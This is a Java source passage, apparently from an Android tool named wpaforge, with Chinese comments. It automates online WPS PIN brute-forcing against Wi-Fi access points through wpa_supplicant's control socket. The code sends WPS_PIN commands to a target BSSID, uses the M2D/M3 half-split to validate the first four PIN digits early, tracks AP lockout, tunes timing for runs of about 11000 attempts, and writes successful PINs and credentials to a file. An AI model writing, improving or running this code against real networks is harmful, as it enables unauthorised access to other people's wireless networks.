            th = new Thread(this::loop, "wps-events");
            th.setDaemon(true);
            th.start();
        }

        private void loop() {
            while (running) {
                try {
                    String s = conn.read();   // 自带 1.2s 超时
                    if (s != null && !s.isEmpty()) buf.append(s + "\n");
                } catch (Throwable ignored) {
                }
            }
        }

        void close() {
            running = false;
            try {
                if (th != null) th.interrupt();
            } catch (Throwable ignored) {
            }
            try {
                conn.close();
            } catch (Throwable ignored) {
            }
        }
    }

    static Stats runOne(Conn c, String bssid, String pin, int timeoutSec, String targetSsid) {
        return runOne(c, bssid, pin, timeoutSec, targetSsid, null);
    }

    static Stats runOne(Conn c, String bssid, String pin, int timeoutSec, String targetSsid,
                        EventReader evr) {
        Stats st = new Stats();
        st.targetBssid = bssid == null ? "" : bssid;
        st.targetSsid = targetSsid == null ? "" : targetSsid;
        String before = c.cmd("STATUS");
        int baseId = parseInt(field(before, "id"), -1);
        st.baseNetId = baseId;
        /* 2026-12-03：任务前基线 —— 目标网络此刻是否**已经**有已保存配置。
         * 这是「同任务关联」的必要条件：如果它本来就在，那么后面读到的
         * 「PSK == PIN」可能来自旧配置，不能当成本次 WPS 下发的证据。
         * 只读文件，不发任何命令。 */
        try {
            st.credentialPreexisting = hasSavedConfig(st.targetSsid);
        } catch (Throwable ignored) {
        }
        long t0 = System.currentTimeMillis();
        logClear();
        /* 接管模式：记下协议日志起点，只解析本轮新增的部分（1.9.103）。 */
        final String protoPath = protoLogPath();
        long protoOff = 0L;
        if (!protoPath.isEmpty()) {
            try {
                java.io.File pf = new java.io.File(protoPath);
                protoOff = pf.isFile() ? pf.length() : 0L;
            } catch (Throwable ignored) {
            }
        }
        /* 事件流打标记：只取本轮新增的协议事件（1.9.102）。 */
        if (evr != null) evr.buf.begin();
        // WPS_PIN 是同步命令：正常时回显 PIN，失败时首字符是 FAIL
        // （FAIL / FAIL-BUSY / FAIL-CHANNEL / FAIL-INFO）。
        // 不检查的话，命令被拒也得白等满整个窗口 —— 长时间跑 11000 次时这个浪费很可观。
        String cmdReply = c.cmd("WPS_PIN " + bssid + " " + pin);
        String rp = cmdReply == null ? "" : cmdReply.trim();
        /* 1.9.102（P0）：FAIL-BUSY 说明 supplicant 还停在上一次的 WPS 流程里。
         * 历史实现把它直接当 CMD_FAIL 丢弃 —— 这才是「第二条起全废」的真因。
         * 正确做法：先清掉残留状态，再重试一次。 */
        /* 1.9.102（P0，真机取证）：**命令是否真的被接受**必须严格判定。
         *
         * 历史实现只判断 `startsWith("FAIL")`。而真实 supplicant 在「命令不存在」时
         * 回的是 `UNKNOWN COMMAND`（不以 FAIL 开头）—— 于是这条被当成「已经发出」，
         * 白等满整个 30 秒窗口，最后记 TIMEOUT。
         *
         * 真机实测（本机 supplicant 被厂商裁剪）：
         *   DISCONNECT / SCAN / WPS_CANCEL / LIST_NETWORKS → "UNKNOWN COMMAND"
         *   WPS_PIN                                        → 回显 PIN（正常路径）
         *
         * 现在只接受两种回复：回显本条 PIN，或 OK。其余一律判「没发出」，
         * 并区分「命令不存在」（CMD_UNSUPPORTED）与「被拒绝」（CMD_FAIL）。
         */
        if (rp.startsWith("UNKNOWN COMMAND")) {
            st.result = "CMD_UNSUPPORTED";
            st.logText = "WPS_PIN reply=" + rp;
            st.elapsedMs = System.currentTimeMillis() - t0;
            st.evReadability = "UNKNOWN";
            return st;
        }
        if (rp.startsWith("FAIL-BUSY")) {
            /* 1.9.102：本机不支持 WPS_CANCEL 时清不掉状态，
             * 只能等一小会儿再试一次；仍忙则记 CMD_BUSY（区别于 CMD_FAIL，
             * 让上层 backoff 去处理，而不是当成「这条 PIN 不对」）。 */
            wpsCancel(c);
            {
                sleep(cancelSupported == 0 ? 1500 : 300);
                String retry = c.cmd("WPS_PIN " + bssid + " " + pin);
                String rp2 = retry == null ? "" : retry.trim();
                if (!rp2.startsWith("FAIL") && rp2.contains(pin)) {
                    rp = rp2;          // 重试成功，继续走正常流程
                    st.busyRecovered = 1;
                } else {
                    st.result = rp2.startsWith("FAIL-BUSY") ? "CMD_BUSY" : "CMD_FAIL";
                    st.logText = "WPS_PIN reply=" + rp + " retry=" + rp2;
                    st.busyRecovered = 0;
                    st.elapsedMs = System.currentTimeMillis() - t0;
                    st.evReadability = "UNKNOWN";
                    return st;
                }
            }
        }
        if (rp.startsWith("FAIL")) {
            st.result = "CMD_FAIL";
            st.logText = "WPS_PIN reply=" + rp;
            st.elapsedMs = System.currentTimeMillis() - t0;
            return st;
        }
        /* 除了「FAIL*」和「UNKNOWN COMMAND」，还必须确认回复里**带着这条 PIN**。
         * 空回复（控制口抖了）说明命令没被处理 —— 不能当成已发出。 */
        if (!rp.contains(pin)) {
            st.result = "CMD_FAIL";
            st.logText = "WPS_PIN reply=(no pin echo) " + rp;
            st.elapsedMs = System.currentTimeMillis() - t0;
            return st;
        }

        long assocStart = 0;
        boolean sawAssociated = false;
        String lastState = "";
        long limitMs = Math.max(3, timeoutSec) * 1000L;
        // 拆半用：M2D 出现后若无进展就提前收工（默认要等 9.5 秒 EAP 重传超时）
        boolean sawM2d = false;
        long m2dAt = 0;
        boolean sawEap = false;
        long eapAt = 0;
        int poll = 0;
        int emptyStatus = 0;
        /** M2D 之后静默多久算「前 4 位不对」。实测正常会一直静默到 9.5s 超时。 */
        final long M2D_STALL_MS = 2500;

        while (System.currentTimeMillis() - t0 < limitMs) {
            String s = c.cmd("STATUS");
            // 控制接口断了会一直返回空。没有这道判断的话，单次尝试要空转到超时才结束；
            // 跑 11000 次时 socket 失效是必然会遇到的事。
            if (s == null || s.trim().isEmpty()) {
                if (++emptyStatus >= 8) {
                    st.result = "LINK_LOST";
                    break;
                }
                sleep(200);
                continue;
            }
            emptyStatus = 0;
            String state = field(s, "wpa_state");
            String km = field(s, "key_mgmt");
            long now = System.currentTimeMillis();

            if (!state.equals(lastState)) {
                lastState = state;
                st.stages++;
            }
            if ("ASSOCIATING".equals(state) || "ASSOCIATED".equals(state)) {
                st.sawAssocPhase = true;
            }
            if ("ASSOCIATED".equals(state)) {
                sawAssociated = true;
                if ("WPS".equals(km)) {
                    st.sawWpsSession = true;
                    // 归属：这次 km=WPS 的会话开在哪个 BSSID 上。
                    // 读不到 bssid 时按目标算 —— 这条会话本来就是我们对目标发的命令开出来的；
                    // 但读到了就别的地方，必须记下来（那是「别的 AP 在跟我们配对」）。
                    String ab = field(s, "bssid");
                    if (ab.isEmpty() || ab.equalsIgnoreCase(st.targetBssid)) {
                        st.sawTargetWpsSession = true;
                    } else {
                        st.sawWpsSessionElsewhere = true;
                    }
                }
                if (assocStart == 0) {
                    assocStart = now;
                    st.assocCount++;
                }
            } else if (assocStart != 0) {
                long dur = now - assocStart;
                if (dur > st.maxAssocMs) st.maxAssocMs = dur;
                assocStart = 0;
            }

            int curId = parseInt(field(s, "id"), -1);
            if (isWpsHit(baseId, curId, state, km)) {
                // 「状态像成功」只说明「netId 变了 + 已用非 WPS 的 key_mgmt 连上」。
                // 这**不足以**判命中：手机在这段时间里连上别的网络（回连家里 WiFi、
                // framework 自动切换、另一频段的旧配置）同样满足上面三个条件，
                // 修复前就是这么把「别的网」记成「目标 PIN 命中」的。
                //
                // 归属 + 600ms 复核在这里收齐，交给 WpsHitJudge 出结论：
                //   CONFIRMED → SUCCESS
                //   UNVERIFIED → SUCCESS_UNVERIFIED（记疑似，不停任务）
                st.hitNetId = curId;
                sleep(600);
                String s2 = null;
                try {
                    s2 = c.cmd("STATUS");
                } catch (Throwable ignored) {
                    s2 = null;
                }
                // 读不到复核 ≠ 复核失败：空回复（控制接口抖了一下）只能记「未知」，
                // 拿它当「掉了」会把一条协议确认过的命中降级成「疑似」（假阴性）。
                st.hitConfirm = confirmOf(s2);
                // 归属优先用复核帧：刚连上时那一帧才最可能带着 ssid / bssid / ip
                String f2 = (s2 != null && !s2.trim().isEmpty()) ? s2 : s;
                st.hitState = field(f2, "wpa_state");
                st.hitKeyMgmt = field(f2, "key_mgmt");
                st.hitSsid = field(f2, "ssid");
                st.hitBssid = field(f2, "bssid");
                st.hitIp = field(f2, "ip_address");
                /* 2026-12-03：采集「协议终局成功」这一事实。
                 * 只有日志里真的出现 WPS-SUCCESS / WPS-M8 才算 —— 这是
                 * 「AP 认了这个 PIN 并交付了凭据」的直接证据，比
                 * 「netId 变了 + COMPLETED」强得多。
                 * 读不到就是 false（诚实 UNKNOWN），绝不当成「没成功」。 */
                try {
                    String hitLog = logTail();
                    if (hitLog != null
                            && (hitLog.contains("WPS-SUCCESS") || hitLog.contains("WPS-M8"))) {
                        st.sawWpsTerminalSuccess = true;
                    }
                } catch (Throwable ignored) {
                }
                /* 2026-12-03：核对「已保存口令是否就是本次 PIN」。
                 * 这是唯一能证明「这个 PIN 被 AP 接受」的直接证据：
                 * WPS 把口令下发进系统配置，我们把它读回来比对。 */
                try {
                    /* 2026-12-03（独立复审修复）：同任务关联。
                     *
                     * 原实现只判断「读到的 PSK 是否等于本次 PIN」，这不足以
                     * 证明「本次 WPS 下发了它」：若任务开始前目标网络就已经
                     * 保存着同一条口令（例如用户之前手动连过），读回来的值
                     * 自然相等，会误判为 DIRECT 级证据。
                     *
                     * 现在要求：**任务开始前没有该网络的配置**，且**本次之后
                     * 读到的口令恰好等于本次 PIN**。两者同时成立才认。
                     * 做不到就保持 false（诚实 UNKNOWN），等级停在「待验证」。 */
                    boolean nowMatches = credentialIs(pin, st.hitSsid, st.targetSsid);
                    st.credentialMatchesPin = nowMatches && !st.credentialPreexisting;
                } catch (Throwable ignored) {
                }
                WpsHitJudge.In ev = evidenceOf(st);
                st.hitVerdict = WpsHitJudge.judge(ev);
                st.hitFacts = WpsHitJudge.facts(ev);
                st.hitWhy = WpsHitJudge.why(ev, false);
                st.result = WpsHitJudge.isHit(st.hitVerdict) ? "SUCCESS" : "SUCCESS_UNVERIFIED";
                break;
            }

            // 关联过之后又掉回扫描/断开 → 这一轮的结果已经出来了，不用再等
            boolean fellBack = "SCANNING".equals(state) || "DISCONNECTED".equals(state)
                    || "INACTIVE".equals(state);
            if (sawAssociated && fellBack) {
                st.result = st.sawWpsSession ? "REJECTED" : "NO_ASSOC";
                break;
            }
            // 连关联都没发生过，且已过了给它的时间 → 目标不理我们（多半不在配对窗口）
            if (!st.sawAssocPhase && (now - t0) > NO_ASSOC_GIVEUP_MS) {
                st.result = "NO_RESPONSE";
                break;
            }

            // 每 ~600ms 瞄一眼 supplicant 日志：
            // 看到 WPS-M2D 就记时间，之后若一直没进展 → 前 4 位不对，立刻收工。
            // 这一条把真 WPS 目标的单次耗时从 ~19s 压到 ~8s（拆半 11000 次才有戏）。
            if (++poll % 3 == 0) {
                /* ---- 1.9.102：事件流优先 ----
                 *
                 * 本机 logcat 完全没有 WPS 协议日志（实测 0 行），
                 * 事件通道是唯一能拿到 M2D / M3.. 的途径。
                 * 一旦事件流给出了「M2D 之后还有消息」，就是前 4 位被接受的
                 * 直接证据 —— 立刻收工，这正是拆半省时间的全部价值。
                 *
                 * 只有事件流这一轮没给出任何 WPS 事件时，才回退去读 logcat
                 * （其它 ROM 上日志是完整可用的，不能因为本机没有就把路堵死）。
                 */
                boolean eventsLive = false;
                if (evr != null) {
                    String chunk = evr.buf.sinceMark();
                    if (chunk != null && !chunk.isEmpty()) {
                        WpsEventTap.Facts ef = WpsEventTap.parse(chunk);
                        if (ef.sawAnyWpsEvent) eventsLive = true;
                        st.evAnyWps |= ef.sawAnyWpsEvent;
                        st.evM2D |= ef.sawM2D;
                        st.evAfterM2D |= ef.sawAfterM2D;
                        st.evTerminal |= ef.sawTerminalSuccess;
                        st.evFail |= ef.sawFail;
                        if (ef.failMsg >= 0) st.evFailMsg = ef.failMsg;
                        if (ef.failConfigError >= 0) st.evFailConfigError = ef.failConfigError;
                        st.evReadability = ef.readability().name();
                        if (ef.sawTerminalSuccess) st.sawWpsTerminalSuccess = true;
                        if (ef.sawM2D && !sawM2d) {
                            sawM2d = true;
                            m2dAt = now;
                        }
                        if (ef.sawAfterM2D) {
                            st.logText = ef.raw;
                            st.logKind = "M2D_THEN_MORE";
                            st.result = "HALF_OK";
                            break;
                        }
                    }
                }
                if (eventsLive) {
                    /* 事件流已经在给证据，跳过这轮 logcat（省一次 exec）。 */
                    sleep(200);
                    continue;
                }
                String lt = logTail();
                if (!sawM2d && lt.contains("WPS-M2D")) {
                    sawM2d = true;
                    m2dAt = now;
                } else if (sawM2d && lt.contains("WPS-M3")) {
                    // M2 被接受 —— 前 4 位对了！交给上层判定
                    st.logText = lt;
                    st.logKind = "M2D_THEN_MORE";
                    st.result = "HALF_OK";
                    break;
                }
                if (sawM2d && (now - m2dAt) > M2D_STALL_MS) {
                    st.logText = lt;
                    st.logKind = "M2D_STALL";
                    st.result = "PIN_REJECTED";
                    break;
                }
                // 兜底：EAP 已开始却迟迟等不到 M2D（偶发日志缺失/AP 没回），
                // 也别等满 9.5 秒的 EAP 重传超时。
                if (!sawM2d && !sawEap && lt.contains("EAP-STARTED")) {
                    sawEap = true;
                    eapAt = now;
                }
                if (sawEap && !sawM2d && (now - eapAt) > 4000) {
                    st.logText = lt;
                    st.logKind = "EAP_STALL";
                    st.result = "PIN_REJECTED";
                    break;
                }
            }
            sleep(200);
        }
        if (assocStart != 0) {
            long dur = System.currentTimeMillis() - assocStart;
            if (dur > st.maxAssocMs) st.maxAssocMs = dur;
        }
        st.elapsedMs = System.currentTimeMillis() - t0;
        if (st.result.startsWith("SUCCESS")) {
            // 命中是最不能丢的事件：日志会轮转、App 可能被杀，所以直接落盘。
            // 疑似命中同样落盘（带 verdict），否则「证据不足」这件事会随日志轮转消失。
            try {
                java.io.FileWriter fw = new java.io.FileWriter(
                        "/data/local/tmp/wpaforge-hit.txt", true);
                fw.write("HIT verdict=" + st.hitVerdict
                        + " bssid=" + bssid + " pin=" + pin
                        + " connBssid=" + st.hitBssid + " ssid=" + st.hitSsid
                        + " targetSsid=" + st.targetSsid + " ip=" + st.hitIp
                        + " confirm=" + st.hitConfirm
                        + " netId=" + st.hitNetId + " baseId=" + st.baseNetId
                        + " facts=" + st.hitFacts + " why=" + st.hitWhy
                        + " time=" + new java.util.Date() + "\n");
                fw.close();
            } catch (Throwable ignored) {
            }
        }
        if (sawM2d) st.m2dToEndMs = System.currentTimeMillis() - m2dAt;
        st.logText = logTail();
        st.logKind = logKind(st.logText);
        /* ---- 1.9.102：把事件流证据并入本轮结果 ----
         *
         * 本机 logcat 完全没有 WPS 协议日志（实测 0 行），
         * 所以事件流是**唯一**可能拿到 M2D / 终局 / FAIL 结构的地方。
         * 这里不判定命中，只记录事实；判定仍由 WpsHitJudge 负责。 */
        try {
            String evText = evr == null ? "" : evr.buf.sinceMark();
            WpsEventTap.Facts ef = WpsEventTap.parse(evText);
            st.evM2D = ef.sawM2D;
            st.evAfterM2D = ef.sawAfterM2D;
            st.evTerminal = ef.sawTerminalSuccess;
            st.evFail = ef.sawFail;
            st.evFailMsg = ef.failMsg;
            st.evFailConfigError = ef.failConfigError;
            st.evAnyWps = ef.sawAnyWpsEvent;
            st.evReadability = ef.readability().name();
            /* 事件流里的终局成功与 logcat 里的等价：都算协议终局证据。
             * 只做「补足」，不覆盖已有的 true。 */
            if (ef.sawTerminalSuccess) st.sawWpsTerminalSuccess = true;
            if (ef.sawM2D) {
                /* 事件流给了 M2D 而 logcat 没给时，仍要能算出时序，
                 * 否则拆半的时间判据一直是 -1。 */
                if (!sawM2d) {
                    sawM2d = true;
                    m2dAt = System.currentTimeMillis();
                }
            }
            /* 事件流给了 M2D 而日志没给 → 用事件结论补齐指纹，
             * 否则「M2D_ONLY（前 4 位未被证实）」这个事实会丢失。 */
            if (st.evM2D && "NONE".equals(st.logKind) && !st.evAfterM2D) {
                st.logKind = "M2D_ONLY";
            }
            if (st.evAfterM2D && !"M2D_THEN_MORE".equals(st.logKind)) {
                st.logKind = "M2D_THEN_MORE";
            }
        } catch (Throwable ignored) {
        }
        /* ---- 1.9.102（P0）：**每次尝试结束都要清 WPS 状态** ----
         *
         * 命中（协议终局成功）时不清：那时 supplicant 正在把凭据写进配置，
         * cancel 有可能打断收尾。其余所有路径一律清，避免下一次 FAIL-BUSY。 */
        /* ---- 接管模式：用 -dd 日志出协议结论（1.9.103） ----
         *
         * 这是本版最重要的一段：以前「WPS 到底走到哪一步」全靠猜
         * （logcat 里没有 WPS 日志）。现在有完整协议日志，
         * E-Hash 校验结论是**规范级权威判据**，可以给出确定答案，
         * 并且能在 AP 不收外部 PIN 时 10 秒收工（省掉 12000 次）。
         */
        if (!protoPath.isEmpty()) {
            try {
                Object[] tail = readProtoTail(protoPath, protoOff);
                String chunk = (String) tail[0];
                WpsProtoLog.Result pr = WpsProtoLog.parse(chunk);
                st.protoVerdict = pr.verdict.name();
                st.protoTerminal = pr.terminal();
                st.protoHash1 = pr.hash1;
                st.protoHash2 = pr.hash2;
                st.protoFailed = pr.failed;
                st.protoFailMsg = pr.failMsg;
                st.protoFailCfg = pr.failConfigError;
                if (pr.sawM2D) st.evM2D = true;
                if (pr.sawMessageExchange) st.evAfterM2D = true;
                if (pr.sawTerminal) st.sawWpsTerminalSuccess = true;
                st.evAnyWps = st.evAnyWps || pr.sawM2D || pr.sawMessageExchange;
                st.evReadability = st.evAnyWps ? "READABLE" : "NOT_OBSERVED";
                if (!pr.excerpt.isEmpty()) st.logText = pr.excerpt;
                /* 结果映射：只做「更诚实的表达」，不改判定链。
                 * ABORT_AFTER_M2D 是明确的早期结论，映射成 REJECTED
                 * （AP 拒了这次注册），而不是 TIMEOUT 那种「不知道」。 */
                if (pr.verdict == WpsProtoLog.Verdict.ABORT_AFTER_M2D
                        && !st.result.startsWith("SUCCESS")) {
                    st.result = "REJECTED";
                    st.logKind = "M2D_ABORT";
                } else if (pr.verdict == WpsProtoLog.Verdict.NO_M2D
                        && "TIMEOUT".equals(st.result)) {
                    st.result = "NO_RESPONSE";
                } else if (pr.verdict == WpsProtoLog.Verdict.AP_LOCKED) {
                    st.apLocked = 1;
                }
            } catch (Throwable ignored) {
            }
        }
        if (!st.result.startsWith("SUCCESS")) {
            wpsCancel(c);
        }
        // 顺手复查一次 beacon：AP 是不是把我们锁了（0x1057）。
        // 这是「跑了半天忽然打不动」最常见的原因，必须每次都能看到。
        try {
            String bs = c.cmd("BSS " + bssid);
            if (bs != null && !bs.trim().isEmpty() && !bs.startsWith("FAIL")) {
                st.apLocked = apSetupLocked(bssField(bs, "ie")) ? 1 : 0;
            }
        } catch (Throwable ignored) {
        }
        return st;
    }

    // ---------------- 工具 ----------------

    /**
     * 读协议日志「自 offset 起」的新内容（1.9.103）。
     *
     * <p>用文件偏移而不是整文件重读：{@code -dd} 日志一次尝试就有几十 KB，
     * 逐条重读会拖慢整个批量（12000 次要跑几小时）。
     *
     * @return {新文本, 新 offset}；读失败返回 {"", offset}
     */
    static Object[] readProtoTail(String path, long offset) {
        if (path == null || path.isEmpty()) return new Object[]{"", offset};
        java.io.RandomAccessFile raf = null;
        try {
            java.io.File f = new java.io.File(path);
            if (!f.isFile()) return new Object[]{"", offset};
            long len = f.length();
            if (len < offset) offset = 0;          // 文件被轮转/截断
            if (len == offset) return new Object[]{"", offset};
            // 上限 512KB：一次尝试不会更多，防意外把内存吃满
            long from = Math.max(offset, len - 524288);
            raf = new java.io.RandomAccessFile(f, "r");
            raf.seek(from);
            byte[] buf = new byte[(int) (len - from)];
            int n = raf.read(buf);
            String s = n > 0 ? new String(buf, 0, n, "UTF-8") : "";
            return new Object[]{s, len};
        } catch (Throwable t) {
            return new Object[]{"", offset};
        } finally {
            try { if (raf != null) raf.close(); } catch (Throwable ignored) { }
        }
    }

    static String exec(String cmd, long timeoutMs) {
        StringBuilder sb = new StringBuilder();
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            final Process fp = p;
            Thread killer = new Thread(() -> {
                try {
                    Thread.sleep(timeoutMs);
                    fp.destroy();
                } catch (Throwable ignored) {
                }
            });
            killer.setDaemon(true);
            killer.start();
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) sb.append(line).append('\n');
            br.close();
            killer.interrupt();
        } catch (Throwable t) {
            if (p != null) p.destroy();
        }
        return sb.toString();
    }

    static void execLocal(String cmd, long ms) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            p.waitFor();
        } catch (Throwable ignored) {
        }
    }

    static String field(String text, String key) {
        if (text == null) return "";
        for (String line : text.split("\n")) {
            int i = line.indexOf('=');
            if (i > 0 && line.substring(0, i).trim().equals(key)) {
                return line.substring(i + 1).trim();
            }
        }
        return "";
    }

    /**
     * WPS 命中判定（纯函数，可离线穷举）。
     *
     * <h3>D3：为什么必须校验 id 的有效性</h3>
     * {@code id} 来自 wpa_supplicant 的 {@code STATUS} 文本。解析失败时
     * {@link #parseInt} 返回 {@code -1}（哨兵）。原判定写作
     * <pre>
     *   curId != baseId && COMPLETED && !WPS
     * </pre>
     * 这在**任一侧解析失败**时都会无条件成立：
     * <ul>
     *   <li>{@code baseId = -1}（STATUS 读失败/超时）而 {@code curId = 0}
     *       → {@code 0 != -1} 成立 → 误报命中；</li>
     *   <li>{@code curId = -1}（这一帧读失败）而 {@code baseId = 3}
     *       → {@code -1 != 3} 成立 → 误报命中。</li>
     * </ul>
     * 换言之：「读不到」被当成了「状态变了」。
     *
     * <h3>修正后的语义</h3>
     * 只有两侧都拿到**有效 id**（{@code >= 0}）且**确实不同**，才算状态变化。
     * 任一侧无效 → 不可判定 → 返回 {@code false}（绝不产生成功结论）。
     *
     * @param baseId  下发 PIN 前的 network id；{@code < 0} = 读失败
     * @param curId   轮询中读到的 network id；{@code < 0} = 读失败
     * @param state   wpa_state
     * @param keyMgmt key_mgmt
     */
    static boolean isWpsHit(int baseId, int curId, String state, String keyMgmt) {
        // D3 修复：任一侧 id 无效（< 0 = 解析失败）时一律视为**不可判定**。
        // 旧实现直接比较 curId != baseId，于是「读不到」会被当成「状态变了」：
        //   baseId=-1 且 curId=0 -> 0 != -1 成立 -> 误报命中（错误 PIN 也可能中招）。
        // 宁可漏判一次（等待后续轮次重新读），也不能把读失败做成成功证据。
        if (baseId < 0 || curId < 0) return false;
        return curId != baseId && "COMPLETED".equals(state) && !"WPS".equals(keyMgmt);
    }

    static int parseInt(String s, int def) {
        try {
            return Integer.parseInt(s.trim());
        } catch (Throwable t) {
            return def;
        }
    }

    static String oneLine(String s) {
        return s == null ? "" : s.replace("\n", " | ").trim();
    }

    static String join(String[] a, int from, int to) {
        StringBuilder sb = new StringBuilder();
        for (int i = from; i < to; i++) {
            if (sb.length() > 0) sb.append(' ');
            sb.append(a[i]);
        }
        return sb.toString();
    }

    static void sleep(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException ignored) {
        }
    }

    /**
     * 探测可用的 supplicant 控制接口（2026-12-03）。
     *
     * <p>策略（保守、可诊断）：
     * <ol>
     *   <li>按 {@link #SOCK_DIRS} 顺序扫描目录，收集所有 socket 文件；</li>
     *   <li>按 {@link #SOCK_IFACE_PREF} 优先排序（wlan0 先，其次 wlan1…），
     *       其余按字典序；</li>
     *   <li>对每个候选**真的连一次**（发 STATUS，看是否有非空回复），
     *       第一个连通的即为可用接口；</li>
     *   <li>全部失败 → 返回 null，并把每一层的失败原因写进 {@link #sockDiag}。</li>
     * </ol>
     *
     * <p>只做「连接 + 一条只读 STATUS」，不发送任何会改变 Wi-Fi 状态的命令 ——
     * 探测本身不能影响用户网络。
     */
    public static String resolveSock() {
        String cached = sockResolved;
        if (cached != null) return cached;

        /* 接管模式：直接指向自带 supplicant 的 socket（不扫系统目录）。 */
        String od = overrideCtrlDir();
        if (!od.isEmpty()) {
            java.io.File f = new java.io.File(od, "wlan0");
            if (f.exists()) {
                sockResolved = f.getAbsolutePath();
                sockDiag = "接管模式: " + sockResolved;
                return sockResolved;
            }
            sockDiag = "接管模式但 socket 不存在: " + f.getAbsolutePath();
            return null;
        }

        java.util.List<String> candidates = new java.util.ArrayList<>();
        StringBuilder why = new StringBuilder();
        for (String dir : SOCK_DIRS) {
            java.io.File d = new java.io.File(dir);
            if (!d.isDirectory()) {
                why.append(dir).append("(无此目录) ");
                continue;
            }
            java.io.File[] fs = d.listFiles();
            if (fs == null) {
                why.append(dir).append("(列不出) ");
                continue;
            }
            for (java.io.File f : fs) {
                if (f.isFile() || f.exists()) candidates.add(f.getAbsolutePath());
            }
        }
        if (candidates.isEmpty()) {
            sockDiag = "未找到任何 supplicant socket：" + why;
            return null;
        }

        // 排序：优先接口名靠前，其余按字典序（保证可复现）
        final java.util.List<String> pref =
                java.util.Arrays.asList(SOCK_IFACE_PREF);
        sortCandidates(candidates, pref);

        for (String path : candidates) {
            if (probeSock(path)) {
                sockResolved = path;
                sockDiag = "已连接：" + path;
                return path;
            }
            why.append(path).append("(连不上) ");
        }
        sockDiag = "socket 存在但全部连不上：" + why;
        return null;
    }

    /**
     * 候选排序（纯函数，可离线测试）：优先表命中的排前面，其余按字典序。
     *
     * <p>抽出来单独测，是因为「wlan0 优先」这个假设在多网卡设备上会出错，
     * 必须有测试钉住「wlan1 / wlp* 也能被选中」。
     */
    static void sortCandidates(java.util.List<String> candidates,
                               java.util.List<String> pref) {
        candidates.sort((a, b) -> {
            int ra = rankOf(a, pref), rb = rankOf(b, pref);
            if (ra != rb) return Integer.compare(ra, rb);
            return a.compareTo(b);
        });
    }

    /** 接口名优先级排序用：命中优先表返回下标，否则返回大值。包级可见，供离线测试。 */
    static int rankOf(String path, java.util.List<String> pref) {
        String name = path.substring(path.lastIndexOf('/') + 1);
        int i = pref.indexOf(name);
        return i < 0 ? pref.size() : i;
    }

    /**
     * 真的连一次并读一条 STATUS，判断该 socket 是否可用。
     *
     * <p>判据不是「connect 没抛异常」—— DGRAM socket 的 connect 不校验对端。
     * 必须发一条 STATUS 并拿到**非空**回复才算通过。
     */
    public static boolean probeSock(String path) {
        LocalSocket s = null;
        try {
            String name = "wpfprobe_" + android.os.Process.myPid()
                    + "_" + (System.nanoTime() % 1000000);
            s = new LocalSocket(LocalSocket.SOCKET_DGRAM);
            s.bind(new LocalSocketAddress(name, LocalSocketAddress.Namespace.ABSTRACT));
            s.connect(new LocalSocketAddress(path, LocalSocketAddress.Namespace.FILESYSTEM));
            s.setSoTimeout(1200);
            OutputStream os = s.getOutputStream();
            os.write("STATUS".getBytes("UTF-8"));
            os.flush();
            byte[] buf = new byte[8192];
            int n = s.getInputStream().read(buf);
            if (n <= 0) return false;
            String reply = new String(buf, 0, n, "UTF-8");
            if (reply == null || reply.trim().isEmpty()) return false;
            /* 2026-12-03（独立复审修复）：**不能只看「有没有回复」**。
             *
             * 同目录下可能还有别的 unix socket（hostapd、p2p 等），
             * 它们对任何输入也可能回一段非空内容。若只判非空，
             * 就会把「连上了 hostapd」当成「连上了 wpa_supplicant」，
             * 后续 WPS_PIN 命令全部无效，而环境检查还报「可用」。
             *
             * 判据：回复必须是 wpa_supplicant 的 STATUS 形态 ——
             * 含 {@code key=value} 行，且出现 supplicant 特有的键名之一。
             * 这与本文件其它地方解析 STATUS 的口径一致。 */
            return looksLikeSupplicantStatus(reply);
        } catch (Throwable t) {
            return false;
        } finally {
            if (s != null) {
                try { s.close(); } catch (Throwable ignored) { }
            }
        }
    }

    /** 清空探测缓存（selftest 与「重新检测」按钮用）。 */
    public static void resetSockProbe() {
        sockResolved = null;
        sockDiag = "未探测";
    }

    /** 最近一次 socket 探测结论（供 UI 显示具体原因）。 */
    public static String sockDiagnosis() {
        return sockDiag;
    }

    /** 控制接口连接。每次绑定唯一 abstract 名称，避免遗留地址冲突。 */
    static final class Conn {
        final LocalSocket sock;
        final OutputStream os;
        final InputStream is;

        Conn() throws Exception {
            String name = "wpaforge_" + android.os.Process.myPid()
                    + "_" + (System.nanoTime() % 1000000);
            sock = new LocalSocket(LocalSocket.SOCKET_DGRAM);
            sock.bind(new LocalSocketAddress(name, LocalSocketAddress.Namespace.ABSTRACT));
            String path = resolveSock();
            if (path == null) {
                throw new java.io.IOException("supplicant control socket not found: " + sockDiag);
            }
            sock.connect(new LocalSocketAddress(path, LocalSocketAddress.Namespace.FILESYSTEM));
            sock.setSoTimeout(1200);
            os = sock.getOutputStream();
            is = sock.getInputStream();
        }

        /** 只读一次，不发送命令 —— 用于收 supplicant 事件流。 */
        String read() {
            try {
                byte[] buf = new byte[65536];
                int n = is.read(buf);
                return n > 0 ? new String(buf, 0, n, "UTF-8") : "";
            } catch (Throwable t) {
                return "";
            }
        }

        String cmd(String c) {
            try {
                os.write((c + "\n").getBytes("UTF-8"));
                os.flush();
            } catch (Throwable t) {
                return "";
            }
            try {
                byte[] buf = new byte[65536];
                int n = is.read(buf);
                return n > 0 ? new String(buf, 0, n, "UTF-8") : "";
            } catch (Throwable t) {
                return "";
            }
        }

        void close() {
            try {
                sock.close();
            } catch (Throwable ignored) {
            }
        }
    }
}
